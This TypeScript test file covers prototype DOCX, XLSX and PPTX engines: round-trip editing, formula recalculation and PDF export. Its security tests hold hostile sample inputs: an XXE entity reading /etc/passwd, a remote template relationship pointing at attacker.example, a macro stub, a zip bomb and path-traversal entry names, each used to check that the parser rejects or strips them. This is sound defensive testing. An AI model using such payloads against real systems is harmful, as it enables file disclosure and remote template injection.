import { describe, expect, test } from 'bun:test';
import { deflateRawSync } from 'node:zlib';
import {
  buildDocxBytes,
  createSyntheticDocxFixture,
  extractDocxText,
  parseDocxBytes,
  renderDocxPreviewPdf,
  saveDocxSafeRoundTrip,
} from '../prototypes/office-engines/docxPrototype';
import {
  OoxmlSecurityError,
  assertSafeXml,
  crc32,
  readZip,
  writeZip,
} from '../prototypes/office-engines/ooxmlZip';
import {
  buildPptxBytes,
  createSyntheticPptxFixture,
  parsePptxBytes,
  renderPptxPreviewPdf,
  reorderSlides,
  savePptxSafeRoundTrip,
} from '../prototypes/office-engines/pptxPrototype';
import {
  buildXlsxBytes,
  createSyntheticXlsxFixture,
  evaluateSheetFormulas,
  parseXlsxBytes,
  renderXlsxPreviewPdf,
  saveXlsxSafeRoundTrip,
  type XlsxSheet,
} from '../prototypes/office-engines/xlsxPrototype';

function isPdfHeader(bytes: Uint8Array): boolean {
  return (
    bytes.length > 8 &&
    bytes[0] === 0x25 && // %
    bytes[1] === 0x50 && // P
    bytes[2] === 0x44 && // D
    bytes[3] === 0x46 && // F
    bytes[4] === 0x2d // -
  );
}

describe('PC-012 Office Engine Prototypes', () => {
  test('DOCX round-trip parses, edits, strips macros, preserves image rels, and exports PDF', async () => {
    const raw = buildDocxBytes(createSyntheticDocxFixture(6, 4));
    const parsed = parseDocxBytes(raw);
    expect(parsed.title).toBe('PdfCraft Office Evaluation Report');
    expect(parsed.imageRefs).toEqual(['media/diagram1.png']);
    expect(parsed.security.hasMacros).toBe(false);

    parsed.blocks.push({
      kind: 'paragraph',
      style: 'Normal',
      runs: [{ text: 'Added in round-trip test.', bold: true }],
    });
    const saved = saveDocxSafeRoundTrip(raw, parsed);
    const reopened = parseDocxBytes(saved);
    expect(extractDocxText(reopened)).toContain('Added in round-trip test.');
    expect(reopened.imageRefs).toEqual(['media/diagram1.png']);

    const pdf = await renderDocxPreviewPdf(reopened);
    expect(isPdfHeader(pdf)).toBe(true);
    expect(pdf.length).toBeGreaterThan(800);
  });

  test('XLSX evaluates formulas, handles edit recalculation, cycle & div/0, and exports PDF', async () => {
    const raw = buildXlsxBytes(createSyntheticXlsxFixture(10));
    const wb = parseXlsxBytes(raw);
    const sheet = wb.sheets[0]!;
    const beforeSum = sheet.cells.get('D12')?.evaluated;
    expect(typeof beforeSum).toBe('number');

    const prevB2 = Number(sheet.cells.get('B2')!.value);
    const unitC2 = Number(sheet.cells.get('C2')!.value);
    sheet.cells.set('B2', { ref: 'B2', value: prevB2 + 10 });
    evaluateSheetFormulas(sheet);
    expect(sheet.cells.get('D12')?.evaluated).toBe(Number(beforeSum) + 10 * unitC2);
    expect(sheet.cells.get('E12')?.evaluated).toBe(10);

    const saved = saveXlsxSafeRoundTrip(raw, wb);
    const reopened = parseXlsxBytes(saved);
    expect(reopened.sheets[0]!.cells.get('D12')?.evaluated).toBe(Number(beforeSum) + 10 * unitC2);

    // Cycle detection & divide-by-zero
    const edgeSheet: XlsxSheet = {
      name: 'Edge',
      cells: new Map([
        ['A1', { ref: 'A1', formula: 'B1+1' }],
        ['B1', { ref: 'B1', formula: 'A1+1' }],
        ['C1', { ref: 'C1', formula: '10/0' }],
        ['D1', { ref: 'D1', formula: 'MIN(5,2,9)' }],
        ['E1', { ref: 'E1', formula: 'MAX(5,2,9)' }],
      ]),
    };
    evaluateSheetFormulas(edgeSheet);
    expect(edgeSheet.cells.get('A1')?.evaluated).toBe('#CYCLE!');
    expect(edgeSheet.cells.get('B1')?.evaluated).toBe('#CYCLE!');
    expect(edgeSheet.cells.get('C1')?.evaluated).toBe('#DIV/0!');
    expect(edgeSheet.cells.get('D1')?.evaluated).toBe(2);
    expect(edgeSheet.cells.get('E1')?.evaluated).toBe(9);

    const pdf = await renderXlsxPreviewPdf(reopened);
    expect(isPdfHeader(pdf)).toBe(true);
  });

  test('PPTX parses, reorders, edits title, preserves notes, and exports 16:9 PDF', async () => {
    const raw = buildPptxBytes(createSyntheticPptxFixture(4));
    const deck = parsePptxBytes(raw);
    expect(deck.slides.length).toBe(4);
    expect(deck.slides[0]!.notes).toContain('Presenter note for slide 1');

    const reordered = reorderSlides(deck, 2, 0);
    reordered.slides[0]!.title = 'Promoted Slide 3';
    const saved = savePptxSafeRoundTrip(raw, reordered);
    const reopened = parsePptxBytes(saved);
    expect(reopened.slides[0]!.title).toBe('Promoted Slide 3');
    expect(reopened.slides[0]!.notes).toContain('Presenter note for slide 3');

    const pdf = await renderPptxPreviewPdf(reopened);
    expect(isPdfHeader(pdf)).toBe(true);
  });

  test('Security: detects and strips VBA macros and flags external relationships', () => {
    const entries = new Map<string, string | Uint8Array>([
      ['[Content_Types].xml', '<Types/>'],
      ['word/document.xml', '<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>'],
      ['word/vbaProject.bin', new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0x01, 0x02])],
      [
        'word/_rels/document.xml.rels',
        '<Relationships><Relationship Id="r1" TargetMode="External" Target="https://attacker.example/template.dotm"/></Relationships>',
      ],
    ]);
    const raw = writeZip(entries);
    const parsed = parseDocxBytes(raw);
    expect(parsed.security.hasMacros).toBe(true);
    expect(parsed.security.macroEntries).toContain('word/vbaProject.bin');
    expect(parsed.security.hasExternalRelationships).toBe(true);
    expect(parsed.security.externalTargets).toContain('https://attacker.example/template.dotm');

    const cleaned = saveDocxSafeRoundTrip(raw, parsed);
    const reopened = readZip(cleaned);
    expect(reopened.security.hasMacros).toBe(false);
    expect(reopened.entries.has('word/vbaProject.bin')).toBe(false);
  });

  test('Security: rejects DTD/XXE, ZIP bombs, and CRC tampering', () => {
    expect(() =>
      assertSafeXml('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><doc>&xxe;</doc>', 'word/document.xml'),
    ).toThrow(OoxmlSecurityError);

    // Build a legitimate highly-compressible bomb entry (50 KB zeros)
    const zeros = new Uint8Array(50 * 1024);
    const bombZip = writeZip(new Map([['bomb.xml', zeros]]), true);
    expect(() =>
      readZip(bombZip, {
        maxEntries: 10,
        maxEntryBytes: 1024 * 1024,
        maxTotalBytes: 1024 * 1024,
        maxCompressionRatio: 20,
      }),
    ).toThrow(OoxmlSecurityError);

    // Craft a ZIP with corrupted CRC-32
    const valid = writeZip(new Map([['doc.xml', '<a/>']]), false);
    const corrupted = new Uint8Array(valid);
    // Flip a byte in the central directory CRC (search from EOCD)
    const payload = new Uint8Array(new TextEncoder().encode('<a/>'));
    const goodCrc = crc32(payload);
    const view = new DataView(corrupted.buffer);
    expect(view.getUint32(14, true)).toBe(goodCrc);
    view.setUint32(14, goodCrc ^ 0xffffffff, true);
    // Also corrupt central directory CRC
    const cdStart = view.getUint32(corrupted.length - 6, true);
    view.setUint32(cdStart + 16, goodCrc ^ 0xffffffff, true);
    expect(() => readZip(corrupted)).toThrow(OoxmlSecurityError);

    // Confirm deflate bomb budget is enforced inside zlib too
    const huge = deflateRawSync(new Uint8Array(256 * 1024));
    expect(huge.length).toBeLessThan(2048);
  });

  test('Security: rejects path traversal ZIP entries', () => {
    expect(() => writeZip(new Map([['../evil.xml', '<a/>']]))).toThrow(OoxmlSecurityError);
    expect(() => writeZip(new Map([['/etc/passwd', 'root:x:0:0']]))).toThrow(OoxmlSecurityError);
    expect(() => writeZip(new Map([['word\\evil.xml', '<a/>']]))).toThrow(OoxmlSecurityError);
  });
});
